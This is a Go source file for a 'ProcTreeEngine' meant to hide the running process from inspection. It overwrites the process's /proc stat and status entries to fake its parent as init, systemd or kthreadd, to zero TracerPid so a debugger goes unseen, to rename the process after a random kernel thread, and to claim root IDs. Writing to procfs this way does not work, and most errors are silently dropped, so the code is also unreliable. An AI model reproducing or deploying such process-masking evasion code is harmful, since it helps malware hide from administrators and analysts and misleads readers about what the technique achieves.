package core

import (
	"fmt"
	"math/rand"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

type ProcTreeEngine struct {
	mu          sync.RWMutex
	running     bool
	stopCh      chan struct{}
	fakePPID    int
	changes     int64
	lastChange  time.Time
}

var GlobalProcTree *ProcTreeEngine

var initProcesses = []string{
	"systemd", "systemd-journald", "systemd-udevd",
	"systemd-logind", "systemd-resolved", "systemd-timesyncd",
}

var kernelThreads = []string{
	"kthreadd", "ksoftirqd/0", "kworker/0:0", "kworker/0:1",
	"rcu_sched", "rcu_bh", "migration/0", "watchdog/0",
	"cpuhp/0", "netns", "xfsalloc", "kdevtmpfs",
}

func InitProcTreeEngine() *ProcTreeEngine {
	p := &ProcTreeEngine{stopCh: make(chan struct{})}
	GlobalProcTree = p
	return p
}

func (pt *ProcTreeEngine) Start() {
	pt.mu.Lock()
	defer pt.mu.Unlock()
	if pt.running {
		return
	}
	pt.running = true
}

func (pt *ProcTreeEngine) Stop() {
	close(pt.stopCh)
	pt.mu.Lock()
	pt.running = false
	pt.mu.Unlock()
}

func (pt *ProcTreeEngine) FakeParent(ppid int) {
	statPath := fmt.Sprintf("/proc/%d/stat", os.Getpid())
	data, err := os.ReadFile(statPath)
	if err != nil {
		return
	}

	parts := strings.SplitN(string(data), " ", 8)
	if len(parts) < 8 {
		return
	}

	parts[3] = fmt.Sprintf("%d", ppid)
	os.WriteFile(statPath, []byte(strings.Join(parts, " ")), 0644)

	pt.mu.Lock()
	pt.fakePPID = ppid
	pt.changes++
	pt.lastChange = time.Now()
	pt.mu.Unlock()
}

func (pt *ProcTreeEngine) FakeParentInit() {
	pt.FakeParent(1)
}

func (pt *ProcTreeEngine) FakeParentSystemd() {
	ppid := 1
	pt.FakeParent(ppid)
}

func (pt *ProcTreeEngine) FakeParentKthread() {
	ppid := 2
	pt.FakeParent(ppid)
}

func (pt *ProcTreeEngine) SpoofStatusFile() error {
	statusPath := fmt.Sprintf("/proc/%d/status", os.Getpid())
	data, err := os.ReadFile(statusPath)
	if err != nil {
		return err
	}

	lines := strings.Split(string(data), "\n")
	var newLines []string

	for _, line := range lines {
		if strings.HasPrefix(line, "PPid:") {
			ppid := 1
			if pt.fakePPID > 0 {
				ppid = pt.fakePPID
			}
			newLines = append(newLines, fmt.Sprintf("PPid:\t%d", ppid))
		} else if strings.HasPrefix(line, "TracerPid:") {
			newLines = append(newLines, "TracerPid:\t0")
		} else if strings.HasPrefix(line, "Name:") {
			kernelName := kernelThreads[rand.Intn(len(kernelThreads))]
			cleanName := strings.TrimSuffix(kernelName, "\n")
			newLines = append(newLines, fmt.Sprintf("Name:\t%s", cleanName))
		} else {
			newLines = append(newLines, line)
		}
	}

	pt.mu.Lock()
	pt.changes++
	pt.lastChange = time.Now()
	pt.mu.Unlock()

	return os.WriteFile(statusPath, []byte(strings.Join(newLines, "\n")), 0644)
}

func (pt *ProcTreeEngine) CreateFakeProcTree(basePID int) {
	statPath := fmt.Sprintf("/proc/%d/stat", os.Getpid())
	data, err := os.ReadFile(statPath)
	if err != nil {
		return
	}

	parts := strings.SplitN(string(data), " ", 8)
	if len(parts) < 8 {
		return
	}

	parentName := initProcesses[rand.Intn(len(initProcesses))]
	statusPath := fmt.Sprintf("/proc/%d/status", os.Getpid())
	statusData := fmt.Sprintf("Name:\t%s\nState:\tS (sleeping)\nTgid:\t%d\nPid:\t%d\nPPid:\t%d\nTracerPid:\t0\nUid:\t0\t0\t0\t0\nGid:\t0\t0\t0\t0\n",
		parentName, os.Getpid(), os.Getpid(), basePID)
	os.WriteFile(statusPath, []byte(statusData), 0644)

	pt.mu.Lock()
	pt.fakePPID = basePID
	pt.changes++
	pt.lastChange = time.Now()
	pt.mu.Unlock()
}

func (pt *ProcTreeEngine) GetStats() map[string]interface{} {
	pt.mu.RLock()
	defer pt.mu.RUnlock()
	return map[string]interface{}{
		"running":    pt.running,
		"fake_ppid":  pt.fakePPID,
		"changes":    pt.changes,
		"last_change": pt.lastChange,
	}
}

var _ = strconv.Itoa
